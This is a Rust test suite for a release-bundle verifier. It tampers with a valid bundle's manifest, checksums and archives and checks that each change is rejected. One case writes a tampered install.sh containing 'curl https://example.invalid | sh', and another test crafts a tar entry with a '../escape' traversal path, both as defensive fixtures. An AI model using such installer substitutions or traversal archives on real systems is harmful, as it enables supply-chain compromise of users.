use std::io::Write as _;
use std::path::{Path, PathBuf};

use serde_json::{Value, json};

use crate::kit::archive;
use crate::repo::release::TARGETS;

use super::smoke::ARCHIVE_MEMBERS;
use super::{Verification, Verified, check_request, verify};

const COMMIT: &str = "cccccccccccccccccccccccccccccccccccccccc";
const LINUX: &str = "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz";
const WINDOWS: &str = "gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip";
const SOURCE: &str = "gitserious-0.1.0-rc1-source.tar.gz";

/// Writes `files` (name, contents, mode) below a fresh folder and archives them as
/// `name` in `root`.
fn archive_of(root: &Path, name: &str, files: &[(&str, &str, u32)]) -> std::io::Result<()> {
    let stage = tempfile::tempdir()?;
    for (file, contents, mode) in files {
        let path = stage.path().join(file);
        std::fs::create_dir_all(path.parent().unwrap_or(stage.path()))?;
        std::fs::write(&path, contents)?;
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(&path, std::fs::Permissions::from_mode(*mode))?;
        }
    }
    if Path::new(name).extension() == Some("zip".as_ref()) {
        archive::write_zip(stage.path(), &root.join(name), &["gitserious.exe"])
    } else {
        let executables: Vec<&str> = files
            .iter()
            .filter(|(_, _, mode)| mode & 0o111 != 0)
            .map(|(file, _, _)| *file)
            .collect();
        archive::write_tar_gz(stage.path(), &root.join(name), &executables)
    }
}

fn unix_files(binary_mode: u32) -> Vec<(&'static str, &'static str, u32)> {
    let mut files: Vec<_> = ARCHIVE_MEMBERS
        .iter()
        .map(|name| (*name, *name, 0o644))
        .collect();
    files.push(("gitserious", "binary", binary_mode));
    files.push(("man/man1/gitserious.1", ".TH GITSERIOUS 1", 0o644));
    files.push(("man/man1/gitserious-init.1", ".TH GITSERIOUS-INIT 1", 0o644));
    files
}

/// A valid publish bundle for v0.1.0-rc1 at `COMMIT`, with the installer it ships.
fn bundle() -> std::io::Result<(tempfile::TempDir, PathBuf)> {
    let folder = tempfile::tempdir()?;
    let root = folder.path().join("artifacts");
    std::fs::create_dir(&root)?;
    let installer = folder.path().join("install.sh");
    std::fs::write(&installer, "#!/bin/sh\necho install\n")?;
    let mut targets = Vec::new();
    for target in TARGETS {
        let windows = target.contains("-windows-");
        let name = format!(
            "gitserious-0.1.0-rc1-{target}.{}",
            if windows { "zip" } else { "tar.gz" }
        );
        if windows {
            let mut files: Vec<_> = ARCHIVE_MEMBERS
                .iter()
                .map(|name| (*name, *name, 0o644))
                .collect();
            files.push(("gitserious.exe", "binary", 0o755));
            archive_of(&root, &name, &files)?;
        } else {
            archive_of(&root, &name, &unix_files(0o755))?;
        }
        targets.push(json!({"target": target, "filename": name, "sha256": ""}));
    }
    archive_of(
        &root,
        SOURCE,
        &[("gitserious-0.1.0-rc1/Cargo.toml", "[workspace]", 0o644)],
    )?;
    std::fs::write(
        root.join("CHANGELOG.md"),
        "# Changelog\n\n## [0.1.0] - TBD\n",
    )?;
    std::fs::write(root.join("release-notes.md"), "## [0.1.0] - TBD\n")?;
    std::fs::write(root.join("package-files.txt"), "Cargo.toml\n")?;
    std::fs::copy(&installer, root.join("install.sh"))?;
    let manifest = json!({
        "release_tag": "v0.1.0-rc1",
        "release_mode": "publish",
        "source_commit": COMMIT,
        "workspace_version": "0.1.0",
        "rust_toolchain": "1.96.0",
        "created_at": "2026-08-04T00:00:00Z",
        "targets": targets,
        "source_archive": {"filename": SOURCE, "sha256": ""},
    });
    save(&root, &manifest)?;
    rehash(&root, Rehash::ALL)?;
    Ok((folder, root))
}

fn save(root: &Path, manifest: &Value) -> std::io::Result<()> {
    let text = serde_json::to_string_pretty(manifest).map_err(std::io::Error::other)?;
    std::fs::write(root.join("release-manifest.json"), format!("{text}\n"))
}

fn manifest(root: &Path) -> std::io::Result<Value> {
    serde_json::from_str(&std::fs::read_to_string(
        root.join("release-manifest.json"),
    )?)
    .map_err(std::io::Error::other)
}

/// Which recorded digests to bring up to date after an edit; SHA256SUMS always is.
#[derive(Clone, Copy)]
struct Rehash {
    targets: bool,
    siblings: bool,
    source: bool,
}

impl Rehash {
    const ALL: Self = Self {
        targets: true,
        siblings: true,
        source: true,
    };
}

fn rehash(root: &Path, which: Rehash) -> std::io::Result<()> {
    let mut manifest = manifest(root)?;
    if let Some(targets) = manifest["targets"].as_array_mut() {
        for record in targets.iter_mut().filter(|record| record.is_object()) {
            let Some(name) = record["filename"].as_str().map(str::to_owned) else {
                continue;
            };
            let path = root.join(&name);
            if !path.is_file() {
                continue;
            }
            let digest = archive::sha256_file(&path)?;
            if which.siblings {
                std::fs::write(
                    root.join(format!("{name}.sha256")),
                    format!("{digest}  {name}\n"),
                )?;
            }
            if which.targets && record.get("sha256").is_some() {
                record["sha256"] = json!(digest);
            }
        }
    }
    if which.source
        && manifest["source_archive"].get("sha256").is_some()
        && let Some(name) = manifest["source_archive"]["filename"]
            .as_str()
            .map(str::to_owned)
        && root.join(&name).is_file()
    {
        manifest["source_archive"]["sha256"] = json!(archive::sha256_file(&root.join(name))?);
    }
    save(root, &manifest)?;
    let mut names: Vec<String> = std::fs::read_dir(root)?
        .flatten()
        .filter(|entry| entry.path().is_file())
        .map(|entry| entry.file_name().to_string_lossy().into_owned())
        .filter(|name| name != "SHA256SUMS")
        .collect();
    names.sort();
    let mut sums = String::new();
    for name in names {
        let digest = archive::sha256_file(&root.join(&name))?;
        sums.push_str(&digest);
        sums.push_str("  ");
        sums.push_str(&name);
        sums.push('\n');
    }
    std::fs::write(root.join("SHA256SUMS"), sums)
}

fn verified(root: &Path, installer: &Path, commit: &str) -> Result<Verified, String> {
    verify(&Verification {
        tag: "v0.1.0-rc1",
        mode: "publish",
        artifact_dir: root,
        source_commit: commit,
        installer,
    })
}

#[test]
fn a_valid_bundle_names_each_archive_in_its_outputs() -> std::io::Result<()> {
    let (folder, root) = bundle()?;

    let verified = verified(&root, &folder.path().join("install.sh"), COMMIT)
        .map_err(std::io::Error::other)?;
    let names: Vec<_> = verified.outputs.iter().map(|(name, _)| *name).collect();
    assert_eq!(
        names,
        [
            "linux_x86_64_gnu_archive",
            "linux_x86_64_musl_archive",
            "linux_aarch64_musl_archive",
            "macos_x86_64_archive",
            "macos_aarch64_archive",
            "windows_x86_64_archive",
            "source_archive",
            "manifest_digest",
        ]
    );
    assert_eq!(verified.outputs[0].1, LINUX);
    assert_eq!(verified.outputs[6].1, SOURCE);
    let digest = archive::sha256_file(&root.join("release-manifest.json"))?;
    assert_eq!(verified.outputs[7].1, digest);
    assert_eq!(
        verified.message,
        format!("Verified publish release bundle for v0.1.0-rc1 at {COMMIT} ({digest}).")
    );
    Ok(())
}

/// A change to a valid bundle, and the message the verifier must refuse it with.
type Case = (
    &'static str,
    &'static dyn Fn(&Path) -> std::io::Result<()>,
    &'static str,
);

fn edit_manifest(root: &Path, edit: impl Fn(&mut Value), which: Rehash) -> std::io::Result<()> {
    let mut value = manifest(root)?;
    edit(&mut value);
    save(root, &value)?;
    rehash(root, which)
}

const CASES: &[Case] = &[
    (
        "an extra file",
        &|root| {
            std::fs::write(root.join("unexpected.txt"), "x")?;
            rehash(root, Rehash::ALL)
        },
        "release bundle file set mismatch; missing=[], extra=['unexpected.txt']",
    ),
    (
        "a missing archive",
        &|root| {
            std::fs::remove_file(root.join(WINDOWS))?;
            rehash(root, Rehash::ALL)
        },
        "release bundle file set mismatch; missing=['gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip'], extra=[]",
    ),
    (
        "a folder in the bundle",
        &|root| std::fs::create_dir(root.join("nested")),
        "release bundle contains a non-file entry: nested",
    ),
    (
        "a corrupted archive",
        &|root| {
            std::fs::OpenOptions::new()
                .append(true)
                .open(root.join(LINUX))?
                .write_all(b"corrupt")
        },
        "SHA256SUMS digest mismatch for gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz",
    ),
    (
        "a repeated checksum record",
        &|root| {
            let sums = std::fs::read_to_string(root.join("SHA256SUMS"))?;
            let first = sums.lines().next().unwrap_or_default().to_owned();
            std::fs::write(root.join("SHA256SUMS"), format!("{sums}{first}\n"))
        },
        "duplicate checksum record for CHANGELOG.md in SHA256SUMS",
    ),
    (
        "an empty SHA256SUMS",
        &|root| std::fs::write(root.join("SHA256SUMS"), ""),
        "SHA256SUMS must not be empty",
    ),
    (
        "a malformed checksum record",
        &|root| {
            std::fs::OpenOptions::new()
                .append(true)
                .open(root.join("SHA256SUMS"))?
                .write_all(b"not a record\n")
        },
        "invalid checksum record in SHA256SUMS: not a record",
    ),
    (
        "an unreadable manifest",
        &|root| {
            std::fs::write(root.join("release-manifest.json"), "{")?;
            Ok(())
        },
        "invalid release-manifest.json:",
    ),
    (
        "an extra manifest field",
        &|root| edit_manifest(root, |m| m["extra"] = json!(1), Rehash::ALL),
        "release-manifest.json fields do not match the release contract: ['created_at', 'extra', 'release_mode', 'release_tag', 'rust_toolchain', 'source_archive', 'source_commit', 'targets', 'workspace_version']",
    ),
    (
        "a manifest for another tag",
        &|root| {
            edit_manifest(
                root,
                |m| m["release_tag"] = json!("v0.1.0-rc2"),
                Rehash::ALL,
            )
        },
        "release-manifest.json tag does not match the authorized tag: v0.1.0-rc2 != v0.1.0-rc1",
    ),
    (
        "a manifest for another mode",
        &|root| edit_manifest(root, |m| m["release_mode"] = json!("dry-run"), Rehash::ALL),
        "release-manifest.json mode does not match the authorized mode: dry-run != publish",
    ),
    (
        "a manifest for another commit",
        &|root| {
            edit_manifest(
                root,
                |m| m["source_commit"] = json!("d".repeat(40)),
                Rehash::ALL,
            )
        },
        "release-manifest.json commit does not match the checked-out commit: dddddddddddddddddddddddddddddddddddddddd != cccccccccccccccccccccccccccccccccccccccc",
    ),
    (
        "a malformed workspace version",
        &|root| edit_manifest(root, |m| m["workspace_version"] = json!("0.1"), Rehash::ALL),
        "release-manifest.json contains an invalid workspace version",
    ),
    (
        "a version other than the tag's",
        &|root| {
            edit_manifest(
                root,
                |m| m["workspace_version"] = json!("0.2.0"),
                Rehash::ALL,
            )
        },
        "workspace version 0.2.0 does not match v0.1.0-rc1",
    ),
    (
        "an empty toolchain",
        &|root| edit_manifest(root, |m| m["rust_toolchain"] = json!(""), Rehash::ALL),
        "release-manifest.json contains an invalid Rust toolchain",
    ),
    (
        "a malformed creation time",
        &|root| edit_manifest(root, |m| m["created_at"] = json!("yesterday"), Rehash::ALL),
        "release-manifest.json contains an invalid created_at timestamp",
    ),
    (
        "a source record without a digest",
        &|root| {
            edit_manifest(
                root,
                |m| m["source_archive"] = json!({"filename": SOURCE}),
                Rehash::ALL,
            )
        },
        "release-manifest.json contains an invalid source_archive record",
    ),
    (
        "a source archive named for another version",
        &|root| {
            edit_manifest(
                root,
                |m| m["source_archive"]["filename"] = json!("gitserious-0.1.0-source.tar.gz"),
                Rehash::ALL,
            )
        },
        "release-manifest.json source archive filename does not match the artifact version",
    ),
    (
        "a malformed source digest",
        &|root| {
            edit_manifest(
                root,
                |m| m["source_archive"]["sha256"] = json!("not-a-digest"),
                Rehash {
                    source: false,
                    ..Rehash::ALL
                },
            )
        },
        "release-manifest.json contains an invalid source archive digest",
    ),
    (
        "five targets",
        &|root| {
            edit_manifest(
                root,
                |m| {
                    m["targets"].as_array_mut().map(Vec::pop);
                },
                Rehash::ALL,
            )
        },
        "release-manifest.json must contain exactly 6 targets",
    ),
    (
        "a target record without fields",
        &|root| {
            edit_manifest(
                root,
                |m| m["targets"][0] = json!({"target": "x86_64-unknown-linux-gnu"}),
                Rehash::ALL,
            )
        },
        "release-manifest.json contains an invalid target record at 0",
    ),
    (
        "targets out of order",
        &|root| {
            edit_manifest(
                root,
                |m| {
                    if let Some(targets) = m["targets"].as_array_mut() {
                        targets.swap(0, 1);
                    }
                },
                Rehash::ALL,
            )
        },
        "release-manifest.json target order or filename mismatch at 0",
    ),
    (
        "a target digest other than SHA256SUMS'",
        &|root| {
            edit_manifest(
                root,
                |m| m["targets"][0]["sha256"] = json!("0".repeat(64)),
                Rehash {
                    targets: false,
                    ..Rehash::ALL
                },
            )
        },
        "release-manifest.json digest mismatch for gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz",
    ),
    (
        "a sibling checksum other than SHA256SUMS'",
        &|root| {
            std::fs::write(
                root.join(format!("{LINUX}.sha256")),
                format!("{}  {LINUX}\n", "0".repeat(64)),
            )?;
            rehash(
                root,
                Rehash {
                    siblings: false,
                    ..Rehash::ALL
                },
            )
        },
        "invalid sibling checksum for gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz",
    ),
    (
        "a binary that cannot run",
        &|root| {
            archive_of(root, LINUX, &unix_files(0o644))?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz does not contain an executable gitserious binary",
    ),
    (
        "an archive without the gitserious(1) page",
        &|root| {
            let files: Vec<_> = unix_files(0o755)
                .into_iter()
                .filter(|(name, _, _)| *name != "man/man1/gitserious.1")
                .collect();
            archive_of(root, LINUX, &files)?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz does not contain the gitserious(1) man page",
    ),
    (
        "Unix archives with different man pages",
        &|root| {
            let mut files = unix_files(0o755);
            files.push(("man/man1/gitserious-extra.1", ".TH X 1", 0o644));
            archive_of(
                root,
                "gitserious-0.1.0-rc1-x86_64-unknown-linux-musl.tar.gz",
                &files,
            )?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-x86_64-unknown-linux-musl.tar.gz holds different man pages than the other Unix archives",
    ),
    (
        "an archive without its completions",
        &|root| {
            let files: Vec<_> = unix_files(0o755)
                .into_iter()
                .filter(|(name, _, _)| !name.starts_with("completions/"))
                .collect();
            archive_of(root, LINUX, &files)?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz archive layout does not match the release contract: ['LICENSE-APACHE-2.0', 'LICENSE-MIT', 'README.md', 'gitserious', 'man/man1/gitserious-init.1', 'man/man1/gitserious.1']",
    ),
    (
        "a source digest other than SHA256SUMS'",
        &|root| {
            edit_manifest(
                root,
                |m| m["source_archive"]["sha256"] = json!("a".repeat(64)),
                Rehash {
                    source: false,
                    ..Rehash::ALL
                },
            )
        },
        "release-manifest.json source archive digest does not match SHA256SUMS",
    ),
    (
        "a source archive without Cargo.toml",
        &|root| {
            archive_of(
                root,
                SOURCE,
                &[("gitserious-0.1.0-rc1/README.md", "x", 0o644)],
            )?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-source.tar.gz does not contain the workspace Cargo.toml",
    ),
    (
        "a source path outside its folder",
        &|root| {
            archive_of(
                root,
                SOURCE,
                &[
                    ("gitserious-0.1.0-rc1/Cargo.toml", "x", 0o644),
                    ("other/README.md", "x", 0o644),
                ],
            )?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-source.tar.gz contains a path outside gitserious-0.1.0-rc1/: other/README.md",
    ),
    (
        "an installer other than the commit's",
        &|root| {
            std::fs::write(
                root.join("install.sh"),
                "#!/bin/sh\ncurl https://example.invalid | sh\n",
            )?;
            rehash(root, Rehash::ALL)
        },
        "install.sh does not match scripts/release/install.sh at the verified commit",
    ),
    (
        "a changelog without the version",
        &|root| {
            std::fs::write(root.join("CHANGELOG.md"), "# Changelog\n")?;
            rehash(root, Rehash::ALL)
        },
        "CHANGELOG.md does not contain ## [0.1.0]",
    ),
    (
        "notes without the version",
        &|root| {
            std::fs::write(root.join("release-notes.md"), "Notes.\n")?;
            rehash(root, Rehash::ALL)
        },
        "release-notes.md does not contain ## [0.1.0]",
    ),
    (
        "a folder entry in the Windows archive",
        &|root| {
            let mut zip = zip::ZipWriter::new(std::fs::File::create(root.join(WINDOWS))?);
            zip.add_directory("completions/", zip::write::SimpleFileOptions::default())
                .map_err(std::io::Error::other)?;
            zip.finish().map_err(std::io::Error::other)?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-x86_64-pc-windows-msvc.zip contains an unexpected directory",
    ),
    (
        "a symlink in a Unix archive",
        &|root| {
            let encoder = flate2::write::GzEncoder::new(
                std::fs::File::create(root.join(LINUX))?,
                flate2::Compression::default(),
            );
            let mut builder = tar::Builder::new(encoder);
            let mut link = tar::Header::new_ustar();
            link.set_entry_type(tar::EntryType::Symlink);
            link.set_size(0);
            link.set_mode(0o777);
            builder.append_link(&mut link, "gitserious", "elsewhere")?;
            builder.into_inner()?.finish()?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-x86_64-unknown-linux-gnu.tar.gz contains a non-file member",
    ),
    (
        "an empty source archive",
        &|root| {
            archive_of(root, SOURCE, &[])?;
            rehash(root, Rehash::ALL)
        },
        "gitserious-0.1.0-rc1-source.tar.gz must not be empty",
    ),
    (
        "an empty package list",
        &|root| {
            std::fs::write(root.join("package-files.txt"), "\n")?;
            rehash(root, Rehash::ALL)
        },
        "package-files.txt must not be empty",
    ),
];

#[test]
fn every_broken_rule_is_refused_by_name() -> std::io::Result<()> {
    for (name, edit, message) in CASES {
        let (folder, root) = bundle()?;
        edit(&root)?;
        let result = verified(&root, &folder.path().join("install.sh"), COMMIT);
        assert!(
            result
                .as_ref()
                .is_err_and(|error| error.starts_with(message)),
            "{name}: {result:?}"
        );
    }
    Ok(())
}

#[test]
fn the_request_itself_must_be_verifiable() -> std::io::Result<()> {
    let folder = tempfile::tempdir()?;
    let missing = folder.path().join("missing");

    assert_eq!(
        check_request("v0.1.0", "publish-now", folder.path()),
        Err("RELEASE_MODE must be dry-run or publish; got publish-now.".to_owned())
    );
    assert_eq!(
        check_request("v1", "publish", folder.path()),
        Err("RELEASE_TAG must be dry-run, vX.Y.Z, or vX.Y.Z-rcN; got v1.".to_owned())
    );
    assert_eq!(
        check_request("dry-run", "publish", folder.path()),
        Err("The dry-run sentinel cannot be verified in publish mode.".to_owned())
    );
    assert_eq!(
        check_request("v0.1.0", "publish", &missing),
        Err(format!(
            "Release artifact directory does not exist: {}.",
            missing.display()
        ))
    );
    Ok(())
}

#[test]
fn a_source_path_that_climbs_out_is_unsafe() -> std::io::Result<()> {
    let (folder, root) = bundle()?;
    let encoder = flate2::write::GzEncoder::new(
        std::fs::File::create(root.join(SOURCE))?,
        flate2::Compression::default(),
    );
    let mut builder = tar::Builder::new(encoder);
    for name in [
        "gitserious-0.1.0-rc1/Cargo.toml",
        "gitserious-0.1.0-rc1/../escape",
    ] {
        let mut header = tar::Header::new_gnu();
        header.set_size(1);
        header.set_mode(0o644);
        if let Some(gnu) = header.as_gnu_mut() {
            gnu.name[..name.len()].copy_from_slice(name.as_bytes());
        }
        header.set_cksum();
        builder.append(&header, b"x".as_slice())?;
    }
    builder.into_inner()?.finish()?;
    rehash(&root, Rehash::ALL)?;

    assert_eq!(
        verified(&root, &folder.path().join("install.sh"), COMMIT).map(|_| ()),
        Err("gitserious-0.1.0-rc1-source.tar.gz contains an unsafe path: gitserious-0.1.0-rc1/../escape".to_owned())
    );
    Ok(())
}
